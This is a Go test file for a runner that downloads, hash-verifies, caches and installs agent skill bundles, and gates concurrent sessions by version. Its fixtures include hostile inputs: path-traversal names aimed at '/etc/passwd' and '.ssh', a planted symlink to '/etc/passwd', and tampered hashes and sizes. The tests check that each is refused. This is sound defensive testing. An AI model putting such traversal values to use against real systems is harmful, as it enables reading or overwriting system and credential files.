//go:build unix

package runner

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io/fs"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/ostendorf-cloud/argus/internal/api"
	"github.com/ostendorf-cloud/argus/internal/knowledge"
)

func commitN(n int) string { return fmt.Sprintf("%040x", n) }

func skillText(name string) string {
	return "---\nname: " + name + "\ndescription: The skill " + name + "\n---\n\nBody of " + name + ".\n"
}

// buildKnowledge builds a bundle the way the server does and returns its bytes and reference.
func buildKnowledge(t *testing.T, commit string, files map[string]string, exec ...string) ([]byte, api.KnowledgeRef) {
	t.Helper()
	tree := knowledge.Tree{Commit: commit, Files: map[string][]byte{"argus.yaml": []byte("version: 1\n")}, Exec: map[string]bool{}}
	for p, c := range files {
		tree.Files[p] = []byte(c)
	}
	for _, p := range exec {
		tree.Exec[p] = true
	}
	_, raw, hash, err := knowledge.Build(tree)
	if err != nil {
		t.Fatal(err)
	}
	return raw, api.KnowledgeRef{Commit: commit, Hash: hash, Size: len(raw)}
}

// hostileBundle starts from a good bundle, lets mutate change it and returns bytes and a
// reference that match each other, as a lying server would send them.
func hostileBundle(t *testing.T, mutate func(*api.KnowledgeBundle)) ([]byte, api.KnowledgeRef) {
	t.Helper()
	raw, _ := buildKnowledge(t, commitN(1), map[string]string{"AGENTS.md": "# Rules\n", "skills/alpha/SKILL.md": skillText("alpha")})
	var b api.KnowledgeBundle
	if err := json.Unmarshal(raw, &b); err != nil {
		t.Fatal(err)
	}
	mutate(&b)
	out, err := json.Marshal(b)
	if err != nil {
		t.Fatal(err)
	}
	sum := sha256.Sum256(out)
	return out, api.KnowledgeRef{Commit: b.Commit, Hash: hex.EncodeToString(sum[:]), Size: len(out)}
}

func fileOf(content string, mode int, path string) api.BundleFile {
	sum := sha256.Sum256([]byte(content))
	return api.BundleFile{Path: path, Mode: mode, SHA256: hex.EncodeToString(sum[:]), Content: []byte(content)}
}

// serve makes the fake server answer a hash with these bytes.
func (e *env) serve(hash string, raw []byte) {
	e.server.mu.Lock()
	defer e.server.mu.Unlock()
	if e.server.bundles == nil {
		e.server.bundles = map[string][]byte{}
	}
	e.server.bundles[hash] = raw
}

func (e *env) bundleCalls() int {
	e.server.mu.Lock()
	defer e.server.mu.Unlock()
	return len(e.server.bundleCalls)
}

// install fetches a bundle and installs it, the steps of a job before its session.
func (e *env) install(raw []byte, ref api.KnowledgeRef) *loadedBundle {
	e.t.Helper()
	e.serve(ref.Hash, raw)
	l, unpin, err := e.runner.fetchBundle(context.Background(), &ref)
	if err != nil {
		e.t.Fatal(err)
	}
	e.t.Cleanup(unpin)
	if err := e.runner.installKnowledge(l); err != nil {
		e.t.Fatal(err)
	}
	return l
}

// tree lists the files below dir with their content hash, sorted.
func tree(t *testing.T, dir string) []string {
	t.Helper()
	var out []string
	err := filepath.WalkDir(dir, func(path string, d fs.DirEntry, err error) error {
		if err != nil {
			return err
		}
		rel, _ := filepath.Rel(dir, path)
		switch {
		case d.Type()&fs.ModeSymlink != 0:
			out = append(out, rel+" -> symlink")
		case d.IsDir():
			out = append(out, rel+"/")
		default:
			b, err := os.ReadFile(path)
			if err != nil {
				return err
			}
			sum := sha256.Sum256(b)
			fi, _ := d.Info()
			out = append(out, fmt.Sprintf("%s %o %x", rel, fi.Mode().Perm(), sum[:4]))
		}
		return nil
	})
	if err != nil {
		t.Fatal(err)
	}
	sort.Strings(out)
	return out
}

func writeFile(t *testing.T, path, content string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, []byte(content), 0o600); err != nil {
		t.Fatal(err)
	}
}

var twoSkills = map[string]string{
	"AGENTS.md":              "# Owner rules\n\nBe brief.\n",
	"skills/alpha/SKILL.md":  skillText("alpha"),
	"skills/alpha/ref/a.md":  "reference a\n",
	"skills/shared/SKILL.md": skillText("shared"),
}

func TestFetchVerifiesTheBundleAndCachesIt(t *testing.T) {
	e := newEnv(t, "")
	raw, ref := buildKnowledge(t, commitN(1), twoSkills, "skills/alpha/ref/a.md")
	e.serve(ref.Hash, raw)
	l, unpin, err := e.runner.fetchBundle(context.Background(), &ref)
	if err != nil {
		t.Fatal(err)
	}
	defer unpin()
	dir := filepath.Join(e.state, "knowledge", ref.Hash)
	if l.dir != dir {
		t.Fatalf("dir = %s", l.dir)
	}
	want := []string{
		"./", "CLAUDE.md 644 ", "bundle.json 644 ", "hooks/", "settings.json 644 ", "skills/", "skills/alpha/", "skills/alpha/SKILL.md 644 ",
		"skills/alpha/ref/", "skills/alpha/ref/a.md 755 ", "skills/shared/", "skills/shared/SKILL.md 644 ",
	}
	got := tree(t, dir)
	if len(got) != len(want) {
		t.Fatalf("tree = %v", got)
	}
	for i := range want {
		if !strings.HasPrefix(got[i], want[i]) {
			t.Fatalf("tree[%d] = %q, want prefix %q\n%v", i, got[i], want[i], got)
		}
	}
	if b, _ := os.ReadFile(filepath.Join(dir, "bundle.json")); !bytes.Equal(b, raw) {
		t.Fatal("bundle.json is not the exact bytes of the bundle")
	}
	md, _ := os.ReadFile(filepath.Join(dir, "CLAUDE.md"))
	first, rest, _ := strings.Cut(string(md), "\n")
	if first != "These are the global instructions of the owner, from the configuration repository at `"+commitN(1)[:12]+"`." || rest != "\n# Owner rules\n\nBe brief.\n" {
		t.Fatalf("CLAUDE.md = %q", md)
	}

	// A second job needs no download.
	if _, unpin2, err := e.runner.fetchBundle(context.Background(), &ref); err != nil {
		t.Fatal(err)
	} else {
		unpin2()
	}
	if n := e.bundleCalls(); n != 1 {
		t.Fatalf("%d downloads, want 1", n)
	}

	// A cache entry that was changed is built again from the verified bytes, when no other job
	// uses the directory. The first job is done here.
	unpin()
	hook := filepath.Join(dir, "skills", "alpha", "SKILL.md")
	if err := os.WriteFile(hook, []byte("changed"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("/etc/passwd", filepath.Join(dir, "skills", "link")); err != nil {
		t.Fatal(err)
	}
	if _, unpin3, err := e.runner.fetchBundle(context.Background(), &ref); err != nil {
		t.Fatal(err)
	} else {
		unpin3()
	}
	if b, _ := os.ReadFile(hook); !strings.Contains(string(b), "Body of alpha") {
		t.Fatalf("the changed file stayed: %q", b)
	}
	if _, err := os.Lstat(filepath.Join(dir, "skills", "link")); err == nil {
		t.Fatal("the foreign link stayed in the cache")
	}
	if n := e.bundleCalls(); n != 1 {
		t.Fatalf("%d downloads after the rebuild, want 1", n)
	}
}

func TestFetchRefusesWhatDoesNotMatchTheJob(t *testing.T) {
	good, ref := buildKnowledge(t, commitN(1), twoSkills)
	flipped := bytes.Clone(good)
	flipped[len(flipped)/2] ^= 1

	cases := []struct {
		name  string
		ref   func(api.KnowledgeRef) api.KnowledgeRef
		serve []byte
		want  string
	}{
		{"hash mismatch with the right size", nil, flipped, "hash of the bundle differs"},
		{"the server sends more than the job names", nil, append(bytes.Clone(good), ' '), "larger than"},
		{"the server sends less than the job names", nil, good[:len(good)-1], "has "},
		{"the job names a size over the cap", func(r api.KnowledgeRef) api.KnowledgeRef { r.Size = knowledge.MaxBundle + 1; return r }, good, "the limit is"},
		{"the job names no size", func(r api.KnowledgeRef) api.KnowledgeRef { r.Size = 0; return r }, good, "the limit is"},
		{"the job names a bad hash", func(r api.KnowledgeRef) api.KnowledgeRef { r.Hash = "../../x"; return r }, good, "invalid bundle hash"},
		{"the job names a bad commit", func(r api.KnowledgeRef) api.KnowledgeRef { r.Commit = "main"; return r }, good, "invalid configuration commit"},
		{"the commit of the bundle differs from the job", func(r api.KnowledgeRef) api.KnowledgeRef { r.Commit = commitN(2); return r }, good, "commit of the bundle differs"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			e := newEnv(t, "")
			r := ref
			if c.ref != nil {
				r = c.ref(ref)
			}
			e.serve(r.Hash, c.serve)
			_, _, err := e.runner.fetchBundle(context.Background(), &r)
			if err == nil || !strings.Contains(err.Error(), c.want) {
				t.Fatalf("err = %v, want %q", err, c.want)
			}
			// Nothing is cached and nothing is left half written.
			entries, _ := os.ReadDir(filepath.Join(e.state, "knowledge"))
			if len(entries) != 0 {
				t.Fatalf("the cache holds %v", entries)
			}
		})
	}
}

func TestAnOversizedAnswerIsNotReadToTheEnd(t *testing.T) {
	e := newEnv(t, "")
	_, ref := buildKnowledge(t, commitN(1), twoSkills)
	e.serve(ref.Hash, bytes.Repeat([]byte("x"), ref.Size+4096))
	_, _, err := e.runner.fetchBundle(context.Background(), &ref)
	if err == nil || !strings.Contains(err.Error(), "larger than") {
		t.Fatalf("err = %v", err)
	}
}

func TestFetchAppliesThePathRulesAgain(t *testing.T) {
	dup := func(b *api.KnowledgeBundle) {
		b.Skills[0].Files = append(b.Skills[0].Files, fileOf("x", 0o644, "Ref.md"), fileOf("x", 0o644, "ref.md"))
	}
	cases := map[string]func(*api.KnowledgeBundle){
		"dot dot":           func(b *api.KnowledgeBundle) { b.Skills[0].Files[0].Path = "../escape" },
		"deep dot dot":      func(b *api.KnowledgeBundle) { b.Skills[0].Files[0].Path = "a/../../escape" },
		"absolute":          func(b *api.KnowledgeBundle) { b.Skills[0].Files[0].Path = "/etc/passwd" },
		"backslash":         func(b *api.KnowledgeBundle) { b.Skills[0].Files[0].Path = `a\b` },
		"empty segment":     func(b *api.KnowledgeBundle) { b.Skills[0].Files[0].Path = "a//b" },
		"dot file":          func(b *api.KnowledgeBundle) { b.Skills[0].Files[0].Path = ".hidden" },
		"nul":               func(b *api.KnowledgeBundle) { b.Skills[0].Files[0].Path = "a\x00b" },
		"too deep":          func(b *api.KnowledgeBundle) { b.Skills[0].Files[0].Path = "a/b/c/d.md" },
		"skill name":        func(b *api.KnowledgeBundle) { b.Skills[0].Name = "../../.ssh" },
		"skill name upper":  func(b *api.KnowledgeBundle) { b.Skills[0].Name = "Alpha" },
		"two skills named":  func(b *api.KnowledgeBundle) { b.Skills = append(b.Skills, b.Skills[0]) },
		"case folded files": dup,
		"mode":              func(b *api.KnowledgeBundle) { b.Skills[0].Files[0].Mode = 0o777 },
		"file hash":         func(b *api.KnowledgeBundle) { b.Skills[0].Files[0].SHA256 = strings.Repeat("0", 64) },
		"no SKILL.md":       func(b *api.KnowledgeBundle) { b.Skills[0].Files[0].Path = "other.md" },
		"empty skill":       func(b *api.KnowledgeBundle) { b.Skills[0].Files = nil },
		"hook with a slash": func(b *api.KnowledgeBundle) { b.Hooks = []api.BundleFile{fileOf("#!/bin/sh\n", 0o755, "../x.sh")} },
		"hook mode":         func(b *api.KnowledgeBundle) { b.Hooks = []api.BundleFile{fileOf("#!/bin/sh\n", 0o644, "x.sh")} },
		"hook hash": func(b *api.KnowledgeBundle) {
			h := fileOf("#!/bin/sh\n", 0o755, "x.sh")
			h.SHA256 = strings.Repeat("1", 64)
			b.Hooks = []api.BundleFile{h}
		},
		"too many hooks": func(b *api.KnowledgeBundle) {
			for i := 0; i <= knowledge.MaxHookFiles; i++ {
				b.Hooks = append(b.Hooks, fileOf("x", 0o755, fmt.Sprintf("h%d.sh", i)))
			}
		},
		"big instructions": func(b *api.KnowledgeBundle) { b.Instructions = strings.Repeat("x", knowledge.MaxInstructions+1) },
		"version":          func(b *api.KnowledgeBundle) { b.Version = 9 },
		"too many skills": func(b *api.KnowledgeBundle) {
			for i := 0; i <= knowledge.MaxBundleSkills; i++ {
				b.Skills = append(b.Skills, api.BundleSkill{Name: fmt.Sprintf("s%d", i), Files: []api.BundleFile{fileOf("x", 0o644, "SKILL.md")}})
			}
		},
	}
	for name, mutate := range cases {
		t.Run(name, func(t *testing.T) {
			e := newEnv(t, "")
			raw, ref := hostileBundle(t, mutate)
			e.serve(ref.Hash, raw)
			_, _, err := e.runner.fetchBundle(context.Background(), &ref)
			if err == nil || !strings.Contains(err.Error(), "invalid") {
				t.Fatalf("err = %v, want a refusal", err)
			}
			// Nothing was written, inside the cache or outside it.
			if entries, _ := os.ReadDir(filepath.Join(e.state, "knowledge")); len(entries) != 0 {
				t.Fatalf("the cache holds %v", entries)
			}
			if _, err := os.Lstat(filepath.Join(e.state, "escape")); err == nil {
				t.Fatal("a file escaped the cache")
			}
		})
	}
}

func TestAnUnknownFieldInTheBundleIsRefused(t *testing.T) {
	e := newEnv(t, "")
	raw, ref := hostileBundle(t, func(*api.KnowledgeBundle) {})
	raw = bytes.Replace(raw, []byte(`{"version"`), []byte(`{"extra":1,"version"`), 1)
	sum := sha256.Sum256(raw)
	ref.Hash, ref.Size = hex.EncodeToString(sum[:]), len(raw)
	e.serve(ref.Hash, raw)
	if _, _, err := e.runner.fetchBundle(context.Background(), &ref); err == nil || !strings.Contains(err.Error(), "does not decode") {
		t.Fatalf("err = %v", err)
	}
}

func TestTheCacheKeepsTheThreeNewestAndWhatIsInUse(t *testing.T) {
	e := newEnv(t, "")
	var refs []api.KnowledgeRef
	for i := 1; i <= 5; i++ {
		raw, ref := buildKnowledge(t, commitN(i), map[string]string{"skills/s/SKILL.md": skillText("s"), "AGENTS.md": fmt.Sprintf("# %d\n", i)})
		e.serve(ref.Hash, raw)
		refs = append(refs, ref)
	}
	var unpins []func()
	for i, ref := range refs {
		_, unpin, err := e.runner.fetchBundle(context.Background(), &ref)
		if err != nil {
			t.Fatal(err)
		}
		// The first bundle stays pinned: a job is about to use it.
		if i == 0 {
			unpins = append(unpins, unpin)
		} else {
			unpin()
		}
		// Distinct modification times decide the order.
		touchAt(t, filepath.Join(e.state, "knowledge", ref.Hash), time.Now().Add(time.Duration(i)*time.Minute))
	}
	e.runner.pruneKnowledge(filepath.Join(e.state, "knowledge"))
	var kept []string
	entries, _ := os.ReadDir(filepath.Join(e.state, "knowledge"))
	for _, en := range entries {
		kept = append(kept, en.Name())
	}
	want := []string{refs[0].Hash, refs[2].Hash, refs[3].Hash, refs[4].Hash}
	sort.Strings(want)
	sort.Strings(kept)
	if strings.Join(kept, ",") != strings.Join(want, ",") {
		t.Fatalf("kept %v, want the pinned and the three newest %v", kept, want)
	}
	for _, u := range unpins {
		u()
	}
	e.runner.pruneKnowledge(filepath.Join(e.state, "knowledge"))
	if entries, _ := os.ReadDir(filepath.Join(e.state, "knowledge")); len(entries) != keepBundles {
		t.Fatalf("%d directories after the unpin, want %d", len(entries), keepBundles)
	}
}

func touchAt(t *testing.T, path string, at time.Time) {
	t.Helper()
	if err := os.Chtimes(path, at, at); err != nil {
		t.Fatal(err)
	}
}

func TestInstallWritesTheInstructionsAndAMarkerAndNoSkills(t *testing.T) {
	e := newEnv(t, "")
	raw, ref := buildKnowledge(t, commitN(1), twoSkills, "skills/alpha/ref/a.md")
	e.install(raw, ref)
	cfg := e.runner.configDir
	got := tree(t, cfg)
	for _, g := range got {
		if strings.HasPrefix(g, "skills") {
			t.Fatalf("a skill went into the shared configuration directory: %v", got)
		}
	}
	for _, want := range []string{"CLAUDE.md 644 ", ".argus-knowledge.json 600 "} {
		found := false
		for _, g := range got {
			found = found || strings.HasPrefix(g, want)
		}
		if !found {
			t.Fatalf("the install lacks %q:\n%v", want, got)
		}
	}
	for _, g := range got {
		if strings.Contains(g, "symlink") {
			t.Fatalf("a symbolic link was created: %v", got)
		}
	}
	m, err := readMarker(cfg)
	if err != nil || !m.Complete || m.Hash != ref.Hash || len(m.Skills) != 0 || len(m.ClaudeMD) != 1 {
		t.Fatalf("marker = %+v, %v", m, err)
	}
	if hash, foreign, err := knowledgeStatus(cfg); err != nil || hash != ref.Hash || len(foreign) != 0 {
		t.Fatalf("status = %q %v %v", hash, foreign, err)
	}
}

func TestSwitchingVersionsRemovesExactlyWhatTheOldOneWrote(t *testing.T) {
	e := newEnv(t, "")
	cfg := e.runner.configDir
	a, refA := buildKnowledge(t, commitN(1), twoSkills)
	b, refB := buildKnowledge(t, commitN(2), map[string]string{
		"AGENTS.md":            "# B\n",
		"skills/beta/SKILL.md": skillText("beta"),
	})
	// Version A comes from an older runner: its skills lie in the configuration directory.
	e.legacyInstall(a, refA)
	// A file of the owner next to the skills is not the runner's.
	writeFile(t, filepath.Join(cfg, "notes.txt"), "mine")
	e.install(b, refB)

	for _, gone := range []string{"skills", "skills/alpha"} {
		if _, err := os.Lstat(filepath.Join(cfg, gone)); err == nil {
			t.Fatalf("%s of version A is still there", gone)
		}
	}
	if s, _ := os.ReadFile(filepath.Join(cfg, "CLAUDE.md")); !strings.HasSuffix(string(s), "# B\n") {
		t.Fatalf("the instructions were not replaced: %q", s)
	}
	if b, _ := os.ReadFile(filepath.Join(cfg, "notes.txt")); string(b) != "mine" {
		t.Fatal("a file of the owner changed")
	}
	// The result is the same as a clean install of B.
	if err := os.Remove(filepath.Join(cfg, "notes.txt")); err != nil {
		t.Fatal(err)
	}
	clean := newEnv(t, "")
	clean.install(b, refB)
	if g, w := tree(t, cfg), tree(t, clean.runner.configDir); strings.Join(g, "\n") != strings.Join(w, "\n") {
		t.Fatalf("switch result:\n%v\nclean install:\n%v", g, w)
	}
}

func TestTheEmptySetRemovesWhatTheRunnerWrote(t *testing.T) {
	e := newEnv(t, "")
	cfg := e.runner.configDir
	raw, ref := buildKnowledge(t, commitN(1), twoSkills)
	e.install(raw, ref)
	writeFile(t, filepath.Join(cfg, "notes.txt"), "mine")
	before := tree(t, cfg)
	if err := e.runner.installKnowledge(nil); err != nil {
		t.Fatal(err)
	}
	after := tree(t, cfg)
	for _, g := range after {
		if strings.HasPrefix(g, "skills/alpha") || strings.HasPrefix(g, "CLAUDE.md") || strings.HasPrefix(g, ".argus-knowledge.json") || strings.HasPrefix(g, "skills/shared") {
			t.Fatalf("%s is left after the empty set\nbefore: %v\nafter: %v", g, before, after)
		}
	}
	if b, _ := os.ReadFile(filepath.Join(cfg, "notes.txt")); string(b) != "mine" {
		t.Fatal("a file of the owner changed")
	}
	// The empty set again changes nothing.
	if err := e.runner.installKnowledge(nil); err != nil {
		t.Fatal(err)
	}
}

func TestAForeignEntryRefusesTheInstallAndDeletesNothing(t *testing.T) {
	cases := map[string]func(t *testing.T, cfg string) []string{
		"a foreign skill": func(t *testing.T, cfg string) []string {
			writeFile(t, filepath.Join(cfg, "skills", "synced", "SKILL.md"), "foreign")
			return []string{"skills/synced"}
		},
		"a foreign CLAUDE.md": func(t *testing.T, cfg string) []string {
			writeFile(t, filepath.Join(cfg, "CLAUDE.md"), "my own instructions")
			return []string{"CLAUDE.md"}
		},
		"both": func(t *testing.T, cfg string) []string {
			writeFile(t, filepath.Join(cfg, "skills", "synced", "SKILL.md"), "foreign")
			writeFile(t, filepath.Join(cfg, "CLAUDE.md"), "mine")
			return []string{"skills/synced", "CLAUDE.md"}
		},
		"a skills directory that is a link": func(t *testing.T, cfg string) []string {
			target := t.TempDir()
			if err := os.Symlink(target, filepath.Join(cfg, "skills")); err != nil {
				t.Fatal(err)
			}
			return []string{"skills (a symbolic link"}
		},
	}
	for name, setup := range cases {
		t.Run(name, func(t *testing.T) {
			e := newEnv(t, "")
			cfg := e.runner.configDir
			names := setup(t, cfg)
			before := tree(t, cfg)
			raw, ref := buildKnowledge(t, commitN(1), twoSkills)
			e.serve(ref.Hash, raw)
			l, unpin, err := e.runner.fetchBundle(context.Background(), &ref)
			if err != nil {
				t.Fatal(err)
			}
			defer unpin()
			err = e.runner.installKnowledge(l)
			var fe *foreignError
			if err == nil || !errors.As(err, &fe) {
				t.Fatalf("err = %v, want a foreign entry error", err)
			}
			for _, n := range names {
				if !strings.Contains(err.Error(), n) {
					t.Fatalf("the error does not name %q: %v", n, err)
				}
			}
			for _, want := range []string{"did not write", "Move them out of that directory", "deleted nothing", cfg} {
				if !strings.Contains(err.Error(), want) {
					t.Fatalf("the error lacks %q: %v", want, err)
				}
			}
			if after := tree(t, cfg); strings.Join(after, "\n") != strings.Join(before, "\n") {
				t.Fatalf("the configuration directory changed\nbefore: %v\nafter: %v", before, after)
			}
			// The empty set is refused the same way: the foreign entry is loaded either way.
			if err := e.runner.installKnowledge(nil); err == nil {
				t.Fatal("the empty set ran beside a foreign entry")
			}
			// The doctor names the same entries.
			c := knowledgeCheck(e.state)
			if c.OK || !c.Required || !strings.Contains(c.Detail, names[0]) {
				t.Fatalf("doctor check = %+v", c)
			}
		})
	}
}

func TestAFileInsideAnInstalledSkillThatTheRunnerDidNotWriteIsForeign(t *testing.T) {
	e := newEnv(t, "")
	raw, ref := buildKnowledge(t, commitN(1), twoSkills)
	e.legacyInstall(raw, ref)
	extra := filepath.Join(e.runner.configDir, "skills", "alpha", "extra.md")
	writeFile(t, extra, "planted")
	err := e.runner.installKnowledge(nil)
	if err == nil || !strings.Contains(err.Error(), "skills/alpha/extra.md") {
		t.Fatalf("err = %v", err)
	}
	if _, err := os.Stat(extra); err != nil {
		t.Fatal("the foreign file was deleted")
	}
}

func TestACrashBetweenCopyAndMarkerIsRepairedByTheNextInstall(t *testing.T) {
	for _, stage := range []string{"marker", "copy"} {
		t.Run(stage, func(t *testing.T) {
			e := newEnv(t, "")
			cfg := e.runner.configDir
			a, refA := buildKnowledge(t, commitN(1), twoSkills)
			b, refB := buildKnowledge(t, commitN(2), map[string]string{"skills/beta/SKILL.md": skillText("beta"), "AGENTS.md": "# B\n"})
			e.install(a, refA)

			// B is interrupted at the stage.
			e.serve(refB.Hash, b)
			lb, unpin, err := e.runner.fetchBundle(context.Background(), &refB)
			if err != nil {
				t.Fatal(err)
			}
			defer unpin()
			e.runner.installStop = func(s string) error {
				if s == stage {
					return fmt.Errorf("crash at %s", s)
				}
				return nil
			}
			if err := e.runner.installKnowledge(lb); err == nil {
				t.Fatal("the crash did not happen")
			}
			e.runner.installStop = nil
			if m, err := readMarker(cfg); err != nil || m.Complete {
				t.Fatalf("marker after the crash = %+v, %v", m, err)
			}
			// The directory is not foreign to the runner: the marker names old and new files.
			if _, foreign, err := knowledgeStatus(cfg); err != nil || len(foreign) != 0 {
				t.Fatalf("after the crash: foreign = %v, %v", foreign, err)
			}

			// The install runs again, here as the same version and then as the old one.
			if err := e.runner.installKnowledge(lb); err != nil {
				t.Fatal(err)
			}
			clean := newEnv(t, "")
			clean.install(b, refB)
			if g, w := tree(t, cfg), tree(t, clean.runner.configDir); strings.Join(g, "\n") != strings.Join(w, "\n") {
				t.Fatalf("repaired install:\n%v\nclean install:\n%v", g, w)
			}
			la, unpinA, err := e.runner.fetchBundle(context.Background(), &refA)
			if err != nil {
				t.Fatal(err)
			}
			defer unpinA()
			if err := e.runner.installKnowledge(la); err != nil {
				t.Fatal(err)
			}
			cleanA := newEnv(t, "")
			cleanA.install(a, refA)
			if g, w := tree(t, cfg), tree(t, cleanA.runner.configDir); strings.Join(g, "\n") != strings.Join(w, "\n") {
				t.Fatalf("install of A after the crash:\n%v\nclean install:\n%v", g, w)
			}
		})
	}
}

func TestTheInstallNeverTouchesTheLoginOrTheSettingsOfTheConfigurationDirectory(t *testing.T) {
	e := newEnv(t, "")
	cfg := e.runner.configDir
	own := map[string]string{
		".credentials.json":        `{"claudeAiOauth":{"accessToken":"secret"}}`,
		".claude.json":             `{"userID":"abc"}`,
		"settings.json":            `{"hooks":{}}`,
		"settings.local.json":      `{}`,
		"projects/p/session.jsonl": "{}\n",
		"history.jsonl":            "{}\n",
		"rules/mine.md":            "a rule of the owner",
	}
	for p, c := range own {
		writeFile(t, filepath.Join(cfg, p), c)
	}
	snapshot := func() map[string]string {
		out := map[string]string{}
		for p := range own {
			b, err := os.ReadFile(filepath.Join(cfg, p))
			if err != nil {
				t.Fatalf("%s: %v", p, err)
			}
			out[p] = string(b)
		}
		return out
	}
	before := snapshot()
	a, refA := buildKnowledge(t, commitN(1), twoSkills)
	b, refB := buildKnowledge(t, commitN(2), map[string]string{"skills/beta/SKILL.md": skillText("beta")})
	e.install(a, refA)
	e.install(b, refB)
	if err := e.runner.installKnowledge(nil); err != nil {
		t.Fatal(err)
	}
	after := snapshot()
	for p, want := range before {
		if after[p] != want {
			t.Fatalf("%s changed", p)
		}
	}
	fi, err := os.Stat(filepath.Join(cfg, ".credentials.json"))
	if err != nil || fi.Mode().Perm() != 0o600 {
		t.Fatalf("credential file mode = %v, %v", fi, err)
	}
}

func TestAMarkerThatCannotBeTrustedStopsTheInstall(t *testing.T) {
	cases := map[string]string{
		"not json":      "{",
		"a path escape": `{"version":1,"hash":"","complete":true,"skills":[{"name":"x","files":["../../.ssh/id"]}],"claude_md_sha256":[]}`,
		"a name escape": `{"version":1,"hash":"","complete":true,"skills":[{"name":"../x","files":["SKILL.md"]}],"claude_md_sha256":[]}`,
		"a bad hash":    `{"version":1,"hash":"zz","complete":true,"skills":[],"claude_md_sha256":[]}`,
		"a bad version": `{"version":7,"hash":"","complete":true,"skills":[],"claude_md_sha256":[]}`,
	}
	for name, content := range cases {
		t.Run(name, func(t *testing.T) {
			e := newEnv(t, "")
			cfg := e.runner.configDir
			writeFile(t, filepath.Join(cfg, markerFile), content)
			writeFile(t, filepath.Join(cfg, "victim"), "keep")
			err := e.runner.installKnowledge(nil)
			if err == nil || !strings.Contains(err.Error(), "marker file") {
				t.Fatalf("err = %v", err)
			}
			if b, _ := os.ReadFile(filepath.Join(cfg, "victim")); string(b) != "keep" {
				t.Fatal("a file was changed")
			}
		})
	}
}

func TestTheGateNeverRunsTwoVersionsAtOnce(t *testing.T) {
	var g knowledgeGate
	var running, maxMixed atomic.Int32
	var mu sync.Mutex
	active := map[string]int{}
	var installs []string
	enter := func(hash string) {
		mu.Lock()
		active[hash]++
		kinds := 0
		for _, n := range active {
			if n > 0 {
				kinds++
			}
		}
		if int32(kinds) > maxMixed.Load() {
			maxMixed.Store(int32(kinds))
		}
		mu.Unlock()
		running.Add(1)
		time.Sleep(15 * time.Millisecond)
		mu.Lock()
		active[hash]--
		mu.Unlock()
		running.Add(-1)
	}
	var wg sync.WaitGroup
	for i := 0; i < 24; i++ {
		hash := []string{"a", "b", "c"}[i%3]
		wg.Go(func() {
			err := g.acquire(context.Background(), hash, func() error {
				mu.Lock()
				defer mu.Unlock()
				if running.Load() != 0 {
					t.Errorf("install of %s while %d sessions run", hash, running.Load())
				}
				installs = append(installs, hash)
				return nil
			})
			if err != nil {
				t.Error(err)
				return
			}
			enter(hash)
			g.release()
		})
	}
	wg.Wait()
	if maxMixed.Load() != 1 {
		t.Fatalf("%d versions ran at the same time", maxMixed.Load())
	}
	if len(installs) < 3 {
		t.Fatalf("installs = %v", installs)
	}
}

func TestSessionsOfOneVersionShareTheGateAndOthersWait(t *testing.T) {
	var g knowledgeGate
	installs := 0
	install := func() error { installs++; return nil }
	ctx := context.Background()
	if err := g.acquire(ctx, "a", install); err != nil {
		t.Fatal(err)
	}
	// The same version joins at once, without an install.
	if err := g.acquire(ctx, "a", install); err != nil {
		t.Fatal(err)
	}
	if installs != 1 {
		t.Fatalf("installs = %d", installs)
	}
	// Another version waits, and a context that ends frees it.
	short, cancel := context.WithTimeout(ctx, 50*time.Millisecond)
	defer cancel()
	if err := g.acquire(short, "b", install); err == nil {
		t.Fatal("version b entered beside version a")
	}
	entered := make(chan struct{})
	go func() {
		_ = g.acquire(ctx, "b", install)
		close(entered)
	}()
	select {
	case <-entered:
		t.Fatal("version b entered while a runs")
	case <-time.After(50 * time.Millisecond):
	}
	// A new session of version a queues behind the waiting b, so b cannot starve.
	joined := make(chan struct{})
	go func() {
		_ = g.acquire(ctx, "a", install)
		close(joined)
	}()
	select {
	case <-joined:
		t.Fatal("version a jumped the queue")
	case <-time.After(50 * time.Millisecond):
	}
	g.release()
	g.release()
	select {
	case <-entered:
	case <-time.After(2 * time.Second):
		t.Fatal("version b did not enter after the sessions of a ended")
	}
	g.release()
	select {
	case <-joined:
	case <-time.After(2 * time.Second):
		t.Fatal("version a did not enter after b ended")
	}
	g.release()
	if installs != 3 {
		t.Fatalf("installs = %d, want one per switch", installs)
	}
}

func TestAFailedInstallLeavesTheVersionUnknown(t *testing.T) {
	var g knowledgeGate
	ctx := context.Background()
	if err := g.acquire(ctx, "a", func() error { return nil }); err != nil {
		t.Fatal(err)
	}
	g.release()
	if err := g.acquire(ctx, "b", func() error { return fmt.Errorf("disk full") }); err == nil {
		t.Fatal("the failure was swallowed")
	}
	if g.current() != "" {
		t.Fatalf("current = %q after a failed install", g.current())
	}
	installs := 0
	if err := g.acquire(ctx, "a", func() error { installs++; return nil }); err != nil || installs != 1 {
		t.Fatalf("the next job did not install again: %v, %d", err, installs)
	}
	g.release()
}

func TestTheWaitAtTheGateIsBoundedByTheWallTime(t *testing.T) {
	e := newEnv(t, "")
	a, refA := buildKnowledge(t, commitN(1), twoSkills)
	b, refB := buildKnowledge(t, commitN(2), map[string]string{"skills/beta/SKILL.md": skillText("beta")})
	e.serve(refA.Hash, a)
	e.serve(refB.Hash, b)
	la, unpinA, err := e.runner.fetchBundle(context.Background(), &refA)
	if err != nil {
		t.Fatal(err)
	}
	defer unpinA()
	lb, unpinB, err := e.runner.fetchBundle(context.Background(), &refB)
	if err != nil {
		t.Fatal(err)
	}
	defer unpinB()
	releaseA, err := e.runner.enterKnowledge(context.Background(), api.Job{MaxWallSeconds: 60}, la)
	if err != nil {
		t.Fatal(err)
	}
	start := time.Now()
	_, err = e.runner.enterKnowledge(context.Background(), api.Job{MaxWallSeconds: 1}, lb)
	if err == nil || !strings.Contains(err.Error(), "waited 1s for the running sessions to end") {
		t.Fatalf("err = %v", err)
	}
	if time.Since(start) > 5*time.Second {
		t.Fatal("the wait was not bounded")
	}
	// A stop of the runner ends the wait at once and is no timeout.
	ctx, cancel := context.WithCancel(context.Background())
	go func() { time.Sleep(50 * time.Millisecond); cancel() }()
